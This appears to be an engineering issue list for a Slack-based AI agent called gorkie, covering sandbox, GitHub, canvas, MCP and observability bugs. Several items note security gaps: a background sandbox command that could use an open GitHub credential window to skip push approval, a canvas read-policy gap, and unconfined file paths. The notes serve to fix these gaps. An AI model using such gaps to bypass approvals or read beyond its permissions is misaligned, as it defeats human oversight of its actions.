  hit rate was 93% overall but 73% on the `morph` provider that `vmc/gorkie`
  routes to, and each provider switch re-reads about 80k uncached. Langfuse's
  per-user sum undercounts the limit (another person was refused at 20:52 UTC
  while Langfuse showed about 1.8M). Not a bug in the counter; a decision on
  the limit or on provider pinning.
- [ ] The chat logger runs at `warn` (`agents/orchestrator.ts`
  `chatOptions.logger`), which hides Chat SDK `message-queued`,
  `message-expired` and `message-dropped` lines, all at info.

Full-read reviews of tools, GitHub and workspace, App Home and prompts (2026-11-30):

- [ ] `update_canvas_table` returns a block position as `tableIndex`
  (confirmed by reading). `tools/canvas/html.ts:212-222` `tableBlocks` records
  each table's index among all blocks; `tools/canvas/table.ts:191,205` returns
  it and `:170` prints "Updated table N", but `match: { by: 'index' }`
  (`:51-58`) indexes the list of tables. Trigger: a second call that feeds
  the returned index back. Fix: return the position within `tables`.
- [ ] `read_conversation_history` accepts `limit: 1000` for a channel read
  (suspected). `tools/slack/read-conversation-history.ts:34` allows 1,000 and
  passes it to `conversations.history`; `@slack/web-api` documents a max of
  999. Trigger: a code-mode program asking for the maximum. Fix: `.max(999)`.
- [ ] `list_canvases` with `scope: 'workspace'` skips the read policy
  (suspected). `tools/canvas/list.ts:78-90` calls `assertReadableChannel` only
  when there is a channel; workspace scope returns titles, timestamps and
  permalinks from `files.list` for everything the bot can see, including
  private channels it is in. Contents stay protected. Trigger: "list all
  canvases in the workspace" from any channel. Fix: filter results through
  `fileChannels` and `assertReadableChannel`, or drop workspace scope.
- [ ] `update_canvas_table` can report a failure after a successful write
  (suspected). `tools/canvas/table.ts:228-233` reads the canvas again right
  after `canvases.edit` and throws if the header or row count differs; if
  Slack's export lags the edit, the model is told to check a write that
  landed and may write again. `assertTableWritten` (`:119-123`) checks only
  header text and row count. No production calls yet.
- [ ] Completed one-shot schedules accumulate (confirmed by reading, low
  impact). A `runAt` schedule stays `completed` after firing; only `wait`
  deletes fired waits, and only on the thread's next `wait`
  (`tools/wait.ts:44-57`). `list_scheduled_tasks`
  (`tools/scheduled-tasks/list.ts:25-30`) returns them all. Trigger: normal
  use over months. Keep the `wait.ts` cleanup; add a prune for completed
  one-shots.
- [ ] `call_slack_api` reports `size` in UTF-16 code units, not bytes
  (`tools/slack/call-api.ts:165`, `body.length`). Cosmetic; not worth a fix on
  its own.
- [ ] A failed resume silently replaces a thread's sandbox (suspected,
  library behaviour). `@mastra/e2b` `findExistingSandbox`
  (`dist/index.js:1966-1978`) returns null on any connect error and a new,
  empty sandbox is created. Trigger: an E2B API error (rate limit, timeout)
  while connecting to a paused sandbox. May explain the `cwd ... does not
  exist` and missing `placeholder.txt` errors listed elsewhere here. Fix needs
  a subclass; worth an upstream issue.
- [ ] `github_push_branch` and a public `github_checkout` fail once on a
  sandbox E2B paused by timeout (suspected). If a turn ends with a job still
  running, the sandbox is not paused and stays cached; 16 minutes later E2B
  pauses it, `requireSandbox` still sees `running`, and `git()` calls
  `e2b.commands.run` outside `retryOnDead` (`tools/github/push.ts:42`,
  `tools/github/checkout.ts:89`). Fix: wrap the body of `git()`
  (`tools/github/git.ts:23-27`) in `sandbox.retryOnDead`.
- [ ] File tools on a run with no thread share one sandbox (suspected, low).
  `workspace/index.ts:95,106` map every contextless run to `__unscoped__`, and
  the filesystem resolver (`:97-104`) does not call `requireSandbox`.
  Scheduled runs now carry context; if any path regresses, `write_file` and
  `read_file` from different people land in the same VM.
- [ ] The GitHub token can expire while a credential window waits its turn
  (minor). `tools/github/git.ts:76` reads the token before `serialize` queues
  the work; a token with just over 5 minutes left is not refreshed, and a
  preceding clone can hold the queue for up to `gitTimeout` (5 minutes).
  Result: one `Authentication failed`. Fix: fetch the token inside `work`.
- [ ] A sandbox that dies mid-operation hides the real git error (minor).
  `tools/github/git.ts:135-138` captures the operation's error, the drops
  then fail with not-found, and the caller gets "Could not close the GitHub
  credential window" (`:162-164`). Fix: attach the captured error as
  `cause`. Also add `sandboxId` to the two error logs at `:148,158`.
- [ ] One undecryptable MCP token hides all of that person's servers
  (confirmed by reading). `db/queries/mcps.ts:23` decrypts inside
  `rows.map`, so one bad token throws for the whole list; `chat/app-home/view.ts`
  renders it as "None yet", and `mcp/user-servers/tools.ts` logs a
  warning and returns no tools. The row cannot be removed from App Home and
  still counts toward the limit of 10. Trigger: a `CREDENTIALS_KEY` change
  before the cleanup SQL runs (related to the `CREDENTIALS_KEY` item below).
  Fix: decrypt per row in a try and return the row with no token and a
  `lastError` asking to add it again.
- [ ] Add the three strings `mcp/errors.ts` strips from `@mastra/mcp` errors to
  `scripts/check-deps.ts`: `Failed to connect to MCP server `, ` (HTTP ` and
  `Error POSTing to endpoint: `.
- [ ] Opted-in people get the opt-in card for a few seconds after a restart
  (suspected). `index.ts:108-111` runs `buildAllowlist()` after Socket Mode
  connects, and until it writes the key `isUserAllowed` returns `false`
  (`lib/allowed-users.ts:21`). Trigger: a mention between connect and
  `[allowlist] opt-in cache built`. Fix: build the allowlist before
  `channels.initialize` resolves, or have `isUserAllowed` await a first-build
  promise.
- [ ] A just-opted-in person can drop off the allowlist for up to 10 minutes
  (suspected). `refreshAllowlist` (`lib/allowed-users.ts:45-60`) pages
  members and then replaces the list; `addAllowedUser` (`:28-43`) is a
  read-modify-write on the same key. An opt-in during a refresh can be
  overwritten, and two simultaneous opt-ins can lose one. Trigger: an opt-in
  in the second or so each refresh runs.
- [ ] "Today is ... (UTC)" is local time (suspected). `prompts/context.ts:9`
  uses `date-fns` `formatISO`, which formats in the process time zone.
  Trigger: a server whose `TZ` is not UTC. Fix:
  `new Date().toISOString().slice(0, 10)`.
- [ ] Opt-in to a private `OPT_IN_CHANNEL` cannot complete (confirmed, only
  if the channel is private). The manifest has `channels:write.invites` but
  not `groups:write.invites`, so the invite at `chat/onboarding.ts:65` fails;
  the person is told to join it themselves, which a private channel does not
  allow, and `addAllowedUser` already ran, so the next refresh removes them.

Round 2 cleanup (2026-11-30):

Group B, low-risk cuts. Typecheck, biome and `verify-mastra-patch` pass;
cspell not run (local Node 22.17). Not tested live.

- [ ] Kept on purpose: `types/tools/schema.ts` `input()`/`output()` and every
  call site, because the wrappers are preferred for readability. Not changed.
- [ ] Skipped: `workspace/index.ts` skills path and `build-template.ts`
  `fileContextPath` via `env.PROJECT_ROOT`. The Mastra CLI does not set
  `PROJECT_ROOT` (only `MASTRA_PROJECT_ROOT`, `mastra/dist/index.js:4880` and
  `:5250`); it comes from the local `.env` and `bun run dev`, so it
  is unknown whether every deployment sets it. The cwd/`import.meta.url`
  fallbacks stay. The stale `src/env.ts` comment that said the CLI injects it
  is corrected.
- [ ] Not done: removing `sandbox` from research's output processors. Research
  runs Slack code mode in the thread's E2B sandbox (`E2BCodeModeTransport`,
  `requireSandbox` in `tools/code-mode/slack.ts`), so the processor's
  lifetime extension is real work for it. Its `processOutputResult` does pause
  the shared sandbox when research finishes while the orchestrator may still
  be using it; worth a look, not changed blind.
- [ ] `tools/github/git.ts` serialize: left alone (GitHub review).

Canvas tables, footer, turn deadline, jobs and cuts (2026-11-29):

- [ ] Skipped: the plaintext MCP token re-encryption in `db/index.ts`
  `runMigrations` (lines 18-37) still runs on every boot. It is one indexed
  `SELECT` that finds nothing once every row starts with `v1.`, and removing
  it is only safe after confirming prod has no plaintext row left (`SELECT
  count(*) FROM mcp_servers WHERE token IS NOT NULL AND token NOT LIKE
  'v1.%'` returns 0). That was not checked, since no database was touched.

YSWS eval round 2 and dev mock tests (2026-11-30):

- [ ] The model did not use `update_canvas_table` for a table dry run on
  `F0CMURX7CRL`; it parsed the canvas HTML itself in code mode and gave a
  correct answer. Before that it called `read_conversation_history` five
  times in a row (once with `limit: 1`, four times with no arguments) and
  used none of the results. Check how canvas tools are offered (deferred via
  `search_tools` or not) and why history was re-read.
- [ ] Subscribe the dev Slack app to `agent_session_stopped` (it is in
  `slack-manifest.json`) so the stop button works on dev.

Full live test pass on dev (2026-11-30), `vmc/gorkie`, posted through a
connector app into #gorkie-testing and the test DM, checked against thread
blocks, Mastra memory tool calls and the dev log:

- [ ] Not tested live: the approval requester refusal (needs a second
  person to click someone else's card; the canvas write in the 2026-11-30 pass did not
  ask for approval), Slack's stop button on dev (event not subscribed). Two
  test turns died because file edits restarted `mastra dev` mid-turn; they
  were rerun with no edits in between.
- [ ] The model sometimes claims a tool is missing when it is offered: asked
  to use `wait`, it searched the deferred catalog, did not find `wait` there,
  and used a one-off schedule instead (the result still arrived on time).
- [ ] A canvas cell read back through `stringifyMarkdown` shows `https\://`
  to the model; the stored canvas text is plain and Slack strips the escape
  on write, so this is cosmetic.

Self-audit follow-ups (2026-11-30):

gorkie's own audit of the 1.1 code was checked claim by claim against the
current code: 5 still true, 3 partly true, 3 already fixed, 1 unverifiable.

- [ ] The forced first `status_update` step is a full model round trip (6.7s
  in one prod trace), the real fixed cost at the start of a turn, not MCP
  setup.
- Already fixed, not to redo: images inlined as text (now real image parts),
  the separate `toolActivity` label map (labels live on each tool), Slack's
  native stop button, streamed uploads in `upload_file`, per-user limits.

Canvas, opt-in and prod feedback (2026-11-29):

- [ ] Prod feedback still open (from Langfuse `bug` and `suggestion` scores,
  2026-11-10 to 29; 17 thumbs up, 13 down): replies in Chinese to English
  speakers although `prompts/personality.ts` says to reply in the writer's
  language (`vmc/gorkie` is a Qwen model); a reply pinged a bounty author
  nobody asked to ping; `!limits` typed without a mention in a thread got no
  reply; view_image returns "Image omitted to stay within the model's image
  limit" late in long threads; long derivations when a person says they are
  confused; a curt "what do you need?" to an empty mention. Suggestions:
  per-channel link checks, a user group tool, channel invites, a per-channel
  allowlist for `post_message`, Figma via MCP.

Mastra upgrade and comment pass (2026-11-29):

- [ ] Swap hand-rolled code for what the new SDK provides, from the upgrade's
  findings.
- [ ] Workarounds the comment pass flagged, not fixed: `onAbort` posts before
  pausing the sandbox only to beat the restart drain deadline
  (`agents/orchestrator.ts`, `chat/turn-drain.ts`); the footer rebuilds the
  turn start from `messageId` or `state.startTime` (`processors/turn-footer.ts`);
  `processors/progress.ts` slices the `agent-research_` prefix that
  `delegated-tools.ts` adds instead of carrying the original tool name;
  `schedule-hooks.ts` falls back to `resourceId` for the creator (the task row
  should store it) and deletes a one-shot before firing; `checkoutAccess` in
  `tools/github/checkout.ts` fails closed without saying so in its name or
  return; `workspace/index.ts` hands out an `__unscoped__` sandbox that
  `requireSandbox` then blocks; the broadcast-mention regex in
  `chat/message.ts` skips `/@channel` in URLs with nothing saying why.

Relevance gate and YSWS answers (2026-11-29):

- [ ] Other Hack Club proxy users fail the same way while it has no credits:
  the `deepseek-v4.1-flash` agent fallback, the summarizer fallback, and image
  generation (`images` in `providers.ts`). Not moved yet.
- [ ] Top-level messages in a channel still need a mention; the gate only runs
  in threads gorkie follows. Not changed.

Code review of the gorkie-1.1 changes (2026-11-20):

- [ ] Quality findings from the same review, not done yet: `post_message` hand-rolls a second limit read before approval instead of `overLimit`; the requester is fetched twice per send and `checkDestination` runs twice; `ctx.userId ?? ''` in `post-message.ts`; `requestContextSchema` in `schedule-hooks.ts` duplicates `channelSchema`; the `files.info` share-list spread is copied in five tools; `activity.ts` id allow-list has dead `job-` and `working-model-` entries; report card text is rendered as mrkdwn so a `<@U…>` in it becomes a live mention; the decided approval card still says "Approve: X"; `activity.ts` (505 lines) and the three pre-turn handlers in `handlers.ts` want splitting.

- [ ] Four prod turns ended with no answer because the thread did not fit the token budget (Oct 19, Nov 9, Nov 14 x2 per the prod log review on 2026-11-15). `TokenLimiterProcessor` in `src/mastra/agents/orchestrator.ts` throws instead of trimming when what it cannot drop (system prompt, tool schemas, the newest messages) is already over `agent.maxTokens.input`, and the person gets nothing. The turn-end notice in `processors/turn-footer.ts` does not run on a thrown turn. Needs: find which part overflowed in those traces, then either trim harder (older tool results first) or post a notice that the thread is too long and a new one is needed.
- [ ] User-connected MCP servers fail without much signal: Falix logged 21 errors Oct 17 to 21, Fathom failed to connect a couple of times. Not a gorkie bug, but worth checking that the person sees why their tools went missing (App Home connections view, or a note in the turn).
- [ ] Subagent rows show only "Done", with none of the subagent's tool steps. `followTask` in `src/mastra/chat/activity.ts` reads nested `tool-call` chunks from `backgroundTaskManager.stream`; either the chunk shape no longer matches `taskChunkSchema` or the stream ends before the steps arrive. Needs one captured chunk to tell which.
- [ ] A model told the user no approval prompt appeared after a `github_push_branch` card had been approved in the thread. The tool result does not say an approval happened, so the model cannot tell.

- [ ] Failures that are still hidden, from a fallback audit. GitHub tools vanish on any build error (`tools/github/index.ts`). A `HEAD` with no `content-length` saves an empty file, and an inner catch in the same file defeats `retryOnDead` (`tools/slack/get-slack-file.ts`). Custom instructions and user MCP tools are silently dropped on a database error (`agents/orchestrator.ts`, `mcp/user-servers/tools.ts`). Five other findings were fixed but never verified live: the ban message when the lookup fails, the opt-in confirmation, the exit on a failed startup, `!stop` on a database error, and pausing under a running task.
- [ ] **Readiness checks before release.** AgentMail: a script using the same MCP client read one real thread and one real message from the inbox, printing only keys and parse results, and both `threadSchema` and `messageSchema` parsed, so the structured-result concern is closed. `agentmail_list_threads` and an invalid `agentmail_get_thread` also behaved through the bot, though the test requester has no threads, so a real owned read through the bot is untested. `send.ts`: a temporary test with mocked Slack and state showed a cleanup failure after a sent message posts once and never says nothing was sent, and a real delivery failure says so and allows a retry. Card first: a reply asked to write `card` before `message` produced one message with text and table and no stray partial, but whether arguments arrived in that order was not checked. Stale draft after abort: not exercised, because a 3,000 word reply appeared all at once at finish, with no visible draft to interrupt. App Home failed usage read: a temporary test hung on the real database and was dropped, so that path is checked by reading only.

- [ ] **Subagent limit behaviour is rough but ends in a reply.** Live test with lowered values, all through a final reply. `subagent.maxSteps` 3: the child returned only a list of gaps, and the orchestrator redid the work itself in a second plan. `subagent.maxTokens` 20,000: reply arrived with 7 cited sources while the plan row showed one Slack search, so whether those pages were read is not known. `backgroundTasks.timeoutMs` 120s with wrap-up at 60s: three children ended at 1m 26s to 1m 48s, all inside the timeout, with empty plan rows even though the reply claimed about 67 pages read. Concurrency 1 and 1: both children finished, but timings do not prove one waited. Open: subagent plan rows go missing on some runs, and the wrap-up prompt can return gaps without findings.

- [ ] **Most of the time to a first response is not the model.** Three dev traces on 2026-11-07: about 6 s from `turn started` to the agent span (the log shows MCP connection failures in that gap), a constant 3.0 s from agent span to `model_generation`, then 3.4 to 10.5 s to the first model call, which itself took 2.4 to 3.7 s. Each later model call is also preceded by about 5 s. Processor spans are filtered out of exports by the core patch, so the gaps are not yet attributed. Measure with them visible.

- [ ] Hack Club image generation is still blocked upstream: the authenticated `google/gemini-3.1-flash-image` chat-completion request on 2026-10-05 returned HTTP 429, `The request would exceed the "OpenRouter top-up wait" spending limit`. The provider spending allowance must be restored before a live generation/edit can succeed; then verify generation and editing in the owner's existing bot instance. No bot process was started or restarted.

- [ ] A background or concurrent command in the sandbox can use the GitHub header while a credential window is open. `withCredential` (`tools/github/git.ts`) injects it for every github.com request from the whole sandbox, so a command that was moved to the background, or one that runs in parallel when approvals are off, can push or call the API and skip both the approval on `github_push_branch` and its main/master refusal. Not built: a refusal to open a window while another call runs in that sandbox.
- [ ] Route the remaining direct `sandbox.e2b.files` reads through `E2BFilesystem.resolve()`. `tools/upload-emoji.ts:68-70` and `tools/slack/upload-file.ts:71,103` pass a model-supplied path straight to `files.read`/`getInfo`, skipping the only thing that confines paths to `/home/user` (`workspace/filesystem.ts:403-415`, which is itself correct: it normalizes before comparing and requires an exact match or a `basePath + '/'` prefix, so there is no `/home/user-evil` bypass). Contained to the sandbox, which holds no real secrets, so this is defence in depth rather than a break, but `upload_file` turns it into an out-of-sandbox read of any file in the VM.
- [ ] Confirm `excludeSpanTypes` actually cut what it was projected to. Measured projection was 80.4% of spans dropped, about 29,000 units a month against the 50,000 free tier. Check the real number in Langfuse after a day rather than trusting the projection, and watch whether losing `processor_run` makes any real debugging harder before this becomes permanent.
- [ ] Remove the temporary leak instrumentation from the server once the `ToolStream` patch has run clean for a week: drop `--preload /usr/local/lib/gorkie/memdiag.mjs` from `/etc/systemd/system/gorkie.service.d/direct-exec.conf`, then delete `/usr/local/lib/gorkie/memdiag.mjs` and `/var/lib/gorkie-diag/`. Never take a heap snapshot from it above about 220MB of JS heap (see `IMPLEMENTED.md`, 2026-10-03); it refuses on its own, but a manual `Bun.generateHeapSnapshot` does not.
- [ ] Report the `WritableStream` leak upstream so the `ToolStream` hunks in `patches/@mastra+core@1.86.0.patch` can be dropped (1.86 still ships the `const self = this` closure). Bun: a `WritableStream` whose underlying sink strongly references the stream is never collected (repro in `IMPLEMENTED.md`, 2026-10-03). Mastra: any strong path from `ToolStream`'s sink back to the instance leaks on Bun (the `const self = this` closure, or an arrow capturing `this`), so the sink has to hold it weakly or not at all. Re-check the hunks on every `@mastra/core` bump, since the dist file names are content hashed.
- [ ] Remove `BUN_OPTIONS=--smol` from `/etc/systemd/system/gorkie.service.d/smol.conf`. It puts Bun in reduced-memory mode, which was right on a 2GB host and now costs throughput for no reason.
- [ ] Verify the streaming file upload against real Slack. The rewrite in `src/mastra/tools/slack/upload-file.ts` streams from the sandbox to Slack's `getUploadURLExternal` endpoint and raises the cap to Slack's own 1GB. It was proved under Node in isolation, including that `duplex: 'half'` is required and that its absence is what broke every upload, but it has never run through the real Slack path. Test a channel, a thread, a DM, and something large.
- [ ] `isUserAllowed` cannot tell "not opted in" from "could not check", and the difference is user-visible. `src/mastra/lib/allowed-users.ts:20-23` catches every error and returns `false`, so a transient state-read failure presents to the user as the onboarding prompt telling them to accept terms in a channel they are already in. Observed 2026-09-12 on the dev instance: `createTables()` threw at `src/mastra/index.ts:83`, which is before `setMastra` and `initialize`, so `chat()` threw "Chat SDK is not initialized yet.", so every mention was answered with "you need to accept the terms". The startup cause is fixed, but the failure mode remains: any future error in that read locks out every user with a message that is actively wrong. Keep the fail-closed default, since an allowlist should deny on doubt, but make the caller distinguish the two so a failed check says something honest rather than sending people to a channel they have already joined.
- [ ] Traces for long agent runs reach 95 MB, and 16 of the 4339 prod traces could not be downloaded at all until the fetch timeout went past 60s. Measured 2026-09-12 on `1fe5cf1933085a7c75e9c3a63e38fde1` (6 minutes, 795 spans): `input` is 85.7 MB of the 95 MB, of which `input.messages` is 55.9 MB, `systemMessages` 14.4 MB, `prompt` 6.7 MB and `tools` 3.5 MB, and `requestContext` adds another 14.6 MB. It is not history growth, the largest span carries only 10 messages. It is duplication: 357 spans each re-serialize the whole `input.messages` array, and with reasoning parts running about 50 KB per assistant message that is roughly 190 KB per span. Every step processor span (`observational-memory`, `workspace-instructions`, `sandbox`) records the full input alongside every `llm:` span. The lever is `customSpanFormatter`, which `BaseExporter` in `@mastra/observability` applies before export and whose own doc comment demonstrates exactly this, trimming `span.input` before it leaves the process. `includeInternalSpans` is the blunter option. Ties into the observability decision in Architecture, since 95 MB spans are expensive in any backend.

- [ ] A second tool approval inside one turn fails with `resumeStream() cannot resume tool call "<id>" because it is not suspended` (`AGENT_RESUME_TOOL_CALL_NOT_SUSPENDED`, `#validateSuspendedToolCallTarget`). Observed 2026-08-25 07:50 UTC on `1.62.0-alpha.9`: the first `github_push_branch` approval resumed fine and threw our own main-branch refusal at 07:46, the second was approved at 07:50 and the run could not find its suspension after the 2 second snapshot poll. The push never ran, confirmed against the API (`gorkie-agent/ai` untouched since 2026-08-07). Only occurrence in the error history back to 2026-08-23, so it arrived with the alpha, though a single sample is not proof. Our patch is not implicated: hunks 7 and 8 sit in the api-error retry path, and every `_buildRenderContext` call site matches the rebased arity. Needs a clean repro (two approvals in one turn, no other tools) before filing upstream.

- [ ] A commit that only exists in the sandbox is not durable. `github_push_branch` is a separate turn from the commit, and the sandbox is paused at turn end and can be collected, so 587d0c5 (67ify footer fix, checks passed, diff clean) was lost between turns and had to be recreated. eve pushes in the same step that commits.
- [ ] `retryOnDead` cannot recover a `SandboxNotReadyError` (noted under Related on mastra-ai/mastra#22197, not yet split out). `get e2b()` (`:730`) throws `SandboxNotReadyError` ("Sandbox is not ready: <id>") whenever `_sandbox` is unset, and that matches no branch of `isSandboxDeadError`, patched or not. So the retry helps a sandbox that died remotely but not one that was never started; only calling `ensureRunning()` before touching `.e2b` covers that, and every caller has to know the distinction.

- [ ] A `github_checkout` clone leaves a private repository on a sandbox that is per thread and outlives the turn, so anyone in that thread can later ask gorkie to read those files. Focus mode only seals the turn that holds the credential, not the filesystem afterwards. Approval on the tool means the person agrees to the clone, but not necessarily to the persistence. Either scope the sandbox per user, clear the checkout at turn end, or say plainly on the approval card that the code stays in a shared workspace.
- [ ] Confirm `git config --global --add safe.directory` is genuinely unnecessary on E2B. eve sets it for `/workspace` and the checkout because Vercel Sandbox snapshots are owned by a builder uid that differs from the session uid. E2B appears to run as one user throughout, and the live clone and push probes both worked without it, but that was a fresh sandbox rather than a resumed one. Worth checking against a paused-and-resumed sandbox before relying on it.

- [ ] `github_push_branch` being in the toolset forces sequential tool execution for every step of every turn once GitHub is connected. `effectiveToolSetRequiresSequentialExecution` (`@mastra/core/dist/agent-DSxJoGjY.js:24043`) drops concurrency from the default 10 to 1 when *any* tool in the active set carries `requireApproval`, whether or not it is called. That does close the credential-window race, but it also serialises unrelated sandbox, file, and search calls. Decide whether to accept the cost or gate the tool more narrowly.

- [ ] Exercise the 8 hour token refresh. `githubAccessToken` refreshes 5 minutes before expiry and disconnects the account when the refresh fails, so a failure is silent apart from a warn log and an App Home that quietly stops saying "Signed in". Worth surfacing that in the GitHub section rather than leaving people to notice.
- [ ] Live-test the approver-identity patch: two people in one thread, gorkie asks A for approval, B clicks Approve. B's click must be ignored and A's must still work. Note B currently gets silence, not a message, since Mastra's handler has no ephemeral path in scope; decide whether that is acceptable or worth widening the patch.
- [ ] `CREDENTIALS_KEY` has no rotation story. Changing it makes every stored GitHub and MCP token undecryptable, and `decryptSecret` would throw on each one rather than prompting a reconnect. At minimum, catch the failure and treat it as disconnected; better, keep a key id in the `v1.` prefix so two keys can be live during a rotation.
- [ ] A user MCP server (Fathom) fails on every reconnect with `invalid_token / No authorization provided` and retries in a loop, filling the log with two stack traces per attempt. Either the stored token is empty or that server wants OAuth rather than a bearer token. Worth backing off after repeated auth failures instead of retrying forever.
- [ ] Consider per-tool overrides on top of the per-server presets, the way the `t3code/mcp-app-home-customization` branch on `imdevarsh/gorkie` does it: a table keyed by user, server, tool, and scope (`global` or `thread`), resolved thread first, then global, then the mode. Worth it only if the three modes prove too coarse in practice. `buildApprovalContext` passes the full request context into the approval function and awaits it, so it needs no patching.
- [ ] Note that "ask only before deleting" still relies on matching tool names against `^(delete|remove)_` for user MCP servers (`approvalFor` in `mcp/user-servers/approval.ts`). GitHub no longer does: it uses the SDK's own `GITHUB_WRITE_TOOLS` list.

- [ ] Live-test the Slack output changes: click a thumbs up and a thumbs down on a turn footer and confirm both record against the right trace, since the click payload shape was never confirmed against a real click. Same turn also exercises the footer's elapsed time and the suggested prompts now coming from adapter config.
- [ ] Handle changing Slack Canvas export sizes in `get_slack_file`.
- [ ] Fix the misleading attachment text in `chat/attachments.ts`. Mastra already inlines png, jpeg, webp and pdf as viewable file parts before we see them, but `:11` overwrites the message with "Slack attachments, not downloaded yet:" and `:24` tells the model to call `get_slack_file`. So the model is told an image it can already see is undownloaded and routes itself through the workspace for no reason. Worth fixing on its own for the wasted round trip, independent of the vision bug.
- [ ] Refactor `tools/slack/call-api.ts` and the Slack code mode tool (`tools/code-mode/slack.ts`); the overlap between raw Slack Web API access and the wrapped Slack tools needs a cleaner boundary. The owner's preference is stronger than a refactor: remove `call_slack_api` entirely, add `uploadEmoji`, then reintroduce raw API access only once it is properly secured.
- [ ] `slack` (code mode) typing status is a flat "is working in Slack…" regardless of what the generated code actually does. Its input is `{ code: string }` (arbitrary TypeScript calling `external_*` functions), so there's no single field to show like `call_slack_api`'s `method`. Cheap fix: regex the `code` arg for `external_([a-zA-Z0-9_]+)\(` calls and list the distinct function names in the status, same non-invasive pattern already used for `grep`'s `pattern`.
- [ ] A turn can finish generating cleanly (`finishReason: 'stop'`, real usage stats) but the reply never reaches Slack. Likely the streaming/posting pipeline (`chat-channel-render` output processor or the Slack post call itself) failing silently after generation succeeds, not a model/provider issue. Needs a concrete repro thread to trace further.
- [ ] Streaming breaks on scheduled task tools. Likely the same root cause as the scheduled-tasks failure fixed 2026-09-13 (woken turn had no channel context -> workspace sandbox resolver threw -> models failed mid-run, surfacing as a streaming break). Re-verify after the `create.ts` ifIdle.requestContext fix; if a fresh scheduled task now streams cleanly, close this.
- [ ] Decide where the 33 GitHub tools live, because right now they are the largest fixed cost in the prompt and the one block tool search cannot see. Measured 2026-09-12 by constructing the real toolset: the exposed 33 come to 34,661 characters of name, description and JSON schema, roughly 8,665 tokens, paid on every turn by every connected person whether or not the thread has anything to do with GitHub. For scale, the full `@github-tools/sdk` surface is 79 tools at about 18,886 tokens, and OM holds message history between roughly 6k and 30k, so the GitHub block alone can exceed the retained conversation. They arrive through the dynamic `tools` function, which `ToolSearchProcessor` does not index (it is configured with `tools: deferredTools`, `topK: 2`), and that is the mechanical cause of the separate known issue where `search_tools` never returns `github_*` and the agent tells people the tools are unavailable and then calls them anyway. The obvious fix, `includeResolvedTools`, is all-or-nothing over the resolved set, so it would also hide `post_message`, `react` and the Slack code-mode tool behind a search, which is clearly worse. The argument for leaving them resident is the one nobody has written down: OM's whole design goal is a stable, cacheable prompt prefix, and tool definitions sit in that prefix, so a tool list that varies per turn invalidates the cache every turn and can cost more than the 8,665 tokens it saves. That points at thread-level gating rather than turn-level search: resolve the GitHub block once per thread on a cheap signal and keep it stable for the rest of the thread, so the prefix stays cacheable within a conversation while a thread about lunch never pays for it. Whatever is decided, fix the `search_tools` lie independently, since the agent misleading people about its own capabilities is a bug at any tool count. **Position revised 2026-09-12 toward putting them in search, after the owner pushed back.** The prompt-cache objection was weaker than stated: we run `storage: 'context'`, where per the processor's own docs "loaded state lives in the conversation messages" (`processors/processors/tool-search.d.ts:160-161`), so a tool loaded once stays loaded for the rest of the thread. That makes the cost one prefix invalidation per thread at first load, not one per turn, which is a very different trade against 8,665 tokens on every turn of every thread that never touches GitHub. Two things to verify before doing it. First, `ToolSearchProcessor` takes a `filter` hook described as "request-aware ... for filtering tools during search, load, and active tool injection" (`:93-96`), which may be the way around `includeResolvedTools` being all-or-nothing, so `post_message` and `react` can stay resident while GitHub goes search-only; that is unverified and is the thing that decides whether this is even possible. Second, and this is the new risk: `storage: 'context'` keeps loaded state in the messages, and observational memory compresses messages away, so a load marker that gets observed and dropped could silently unload the tools mid-thread. Test a long GitHub thread across an observation cycle before trusting it.
- [ ] Get off `patches/@mastra+core@1.66.0.patch` (now `patches/@mastra+core@1.86.0.patch`) and delete it. Asked for more than once and never written down, so it has been silently pinning us to one Mastra version: `package.json` maps `@mastra/core@1.66.0` to it exactly, which means every upgrade breaks the patch and has to be re-derived by hand against two built bundles (`dist/agent-CEHR0Wd8.js` and the matching `.cjs`), not source. Fourteen hunks carrying at least three distinct fixes worth upstreaming separately: a `step-finish` guard so a continued step (retry, in-place or fallback-model escalation) does not close the Slack session and finalize the message early; an approver-identity check so a tool approval from someone other than the person asked is ignored, which is what the open live-test item in Known issues exists to verify; and threading `message.author?.userId` into `_buildRenderContext` so that check has a requester to compare against. Read the whole patch before filing, those three were read off the first 40 lines.
- [ ] The build's "Failed to generate package-lock.json" warning is a false negative and the lockfile it claims to have failed at is sitting right there. Diagnosed 2026-09-12. `@mastra/deployer` runs `execSync("npm install --package-lock-only --force", { cwd: outputDir, stdio: "pipe", timeout: 6e4 })` at `dist/bundler/index.js:261-265` and swallows the result in a bare `catch {}`, so with `stdio: 'pipe'` npm's own output is never shown and every cause prints the same sentence. The build log's elapsed time is 60.06s (`18:00:19.914` to `18:01:19.974`), the 60,000 ms timeout to the millisecond, not a resolution error. `.mastra/output/package-lock.json` is present at 270,566 bytes with `lockfileVersion: 3` and a complete packages map, so npm finished writing it and was then SIGTERMed before exiting, most likely during the audit request that follows every `npm install`. Reproduced the exact command twice against the real output `package.json`: 7.8s in a clean directory and 8.1s with a 619 MB `node_modules.__tmp` alongside it to mimic the move the deployer performs first. So it is not `patchedDependencies` (npm ignores the field), not the copied `patches/`, not the moved `node_modules`, and not a stray `.npmrc`, there is none at the repo root. That leaves host I/O contention at build time, for which the entry below is a concrete candidate. If it recurs the fix is ours: generate the lockfile in `scripts/postbuild.ts` where the timeout is ours to set, or upstream a patch making the 60s configurable and the error visible.
- [ ] A 2.4 GB `observability.duckdb` is living inside `.mastra/output`, the directory that gets deployed. This is the same bug as the 2026-08-16 regression already in `IMPLEMENTED.md`, surviving in a new place rather than a fresh one. `src/mastra/index.ts:48` builds the path as `join(env.PROJECT_ROOT, 'observability.duckdb')` and `env.PROJECT_ROOT` defaults to `process.cwd()` (`src/env.ts:17`), so anything started the way the CLI suggests, `node .mastra/output/index.mjs`, has its cwd inside the output directory and accumulates the trace database there. The repo-root copy is 90 MB; the output copy reached 2,386,571,264 bytes with the disk at 85% full. The `PROJECT_ROOT` default cannot simply change, because `src/mastra/db/index.ts:10` resolves `drizzle/` the same way and `scripts/postbuild.ts` copies that folder into the output deliberately, so cwd-relative is right for the artifact and wrong only for this one file. The exporter is gated as `isProduction ? [] : [new MastraStorageExporter()]`, so confirm this is a local-start artifact rather than something production writes before choosing between pinning the DuckDB path explicitly and excluding it in postbuild. Delete the 2.4 GB file either way.

## Architecture

